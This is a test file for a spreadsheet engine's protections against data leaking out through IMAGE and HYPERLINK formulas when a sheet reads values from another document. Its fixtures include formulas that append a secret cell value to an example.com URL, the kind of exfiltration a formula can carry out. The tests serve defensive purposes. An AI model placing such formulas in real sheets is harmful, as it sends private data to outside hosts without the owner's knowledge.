// The page of a spreadsheet that reads another document (docs/specs/029-sheets/imports.md "What the web is asked"):
// it is told which pictures it may fetch before it holds any value that tells what was read, draws no other, and
// marks the links a formula worked out.
import { describe, expect, it } from 'vitest';
import type { CardSource } from '../cards';
import { SheetLimits } from '../sheet-limits';
import { makeSheets } from '../testing/book';
import { EngineHost } from './engine-host';
import { EnginePort } from './engine-port';
import type { EngineOut } from './engine-protocol';

const CARDS: CardSource = {
  cards: () => [{ key: 1 }],
  knowsField: () => true,
  version: 1,
  fieldOf: () => 'Secret one',
};

function page(cells: Record<string, string>, limits = SheetLimits.spreadsheet) {
  const sheets = makeSheets({ 'Sheet 1': cells });
  const outs: EngineOut[] = [];
  const host: EngineHost = new EngineHost((out) => {
    outs.push(out);
    port.receive(out);
  });
  const port: EnginePort = new EnginePort({
    sheets,
    locale: 'en-GB',
    limits,
    imports: { access: 'allowed', ask: () => undefined },
    send: (msg) => host.receive(msg),
  });
  const work = () => {
    while (host.work(Infinity));
  };
  port.start();
  work();
  const readCards = () => {
    host.setCards(CARDS);
    // One cell a part, so each value reaches the page by itself.
    while (host.work(0));
  };
  return { copy: port.copy, id: sheets[0]!.id, outs, readCards };
}

const PICTURES = {
  A1: '=CARD(1,"Title")',
  // Before the cards arrive its address holds none of them, so the page held it drawn.
  D1: '=IMAGE("https://example.com/"&IFERROR(A1,""))',
  D2: '=IMAGE("https://example.com/own.png")',
};

describe('the page of a spreadsheet that reads another document', () => {
  it('hears of the pictures before the first value read, and never draws another', () => {
    const p = page(PICTURES);
    expect(p.copy.webImages()).toBeNull();
    expect(p.copy.imageOf(p.id, 0, 3)?.url).toBe('https://example.com/');
    p.outs.length = 0;
    p.readCards();
    const told = p.outs.findIndex((o) => o.t === 'web-images');
    const first = p.outs.findIndex((o) => o.t === 'values');
    expect(told).toBeGreaterThanOrEqual(0);
    expect(told).toBeLessThan(first);
    expect(p.copy.webImages()?.toSorted()).toEqual([
      'https://example.com/',
      'https://example.com/own.png',
    ]);
    expect(p.copy.imageOf(p.id, 0, 3)).toBeNull();
    expect(p.copy.imageOf(p.id, 1, 3)?.url).toBe('https://example.com/own.png');
  });

  it('draws no address carrying a value that came before the picture’s own cell was told', () => {
    const p = page(PICTURES);
    p.copy.acceptWebImages(['https://example.com/own.png']);
    p.copy.acceptValue(p.id, 0, 0, 'Secret one');
    p.copy.acceptValue(p.id, 0, 3, '');
    expect(p.copy.imageOf(p.id, 0, 3)).toBeNull();
  });

  it('marks a link a formula worked out, never one typed', () => {
    const p = page({
      A1: '=CARD(1,"Title")',
      D1: '=HYPERLINK("https://example.com/?d="&A1,"Open")',
      D2: '=HYPERLINK("https://example.com/","Open")',
    });
    p.readCards();
    expect(p.copy.webLinkOf(p.id, 0, 3)).toEqual({
      k: 'web',
      href: 'https://example.com/?d=Secret%20one',
      workedOut: true,
    });
    expect(p.copy.webLinkOf(p.id, 1, 3)).toEqual({ k: 'web', href: 'https://example.com/' });
  });

  it('leaves the links of a spreadsheet reading nothing elsewhere, and of a Plan Sheet, as they are', () => {
    const link = { A2: 'x', D1: '=HYPERLINK("https://example.com/"&A2)' };
    const own = page(link);
    expect(own.copy.webLinkOf(own.id, 0, 3)?.workedOut).toBeUndefined();
    const plan = page({ ...link, A1: '=CARD(1,"Title")' }, SheetLimits.plan);
    plan.readCards();
    expect(plan.copy.webLinkOf(plan.id, 0, 3)?.workedOut).toBeUndefined();
  });
});
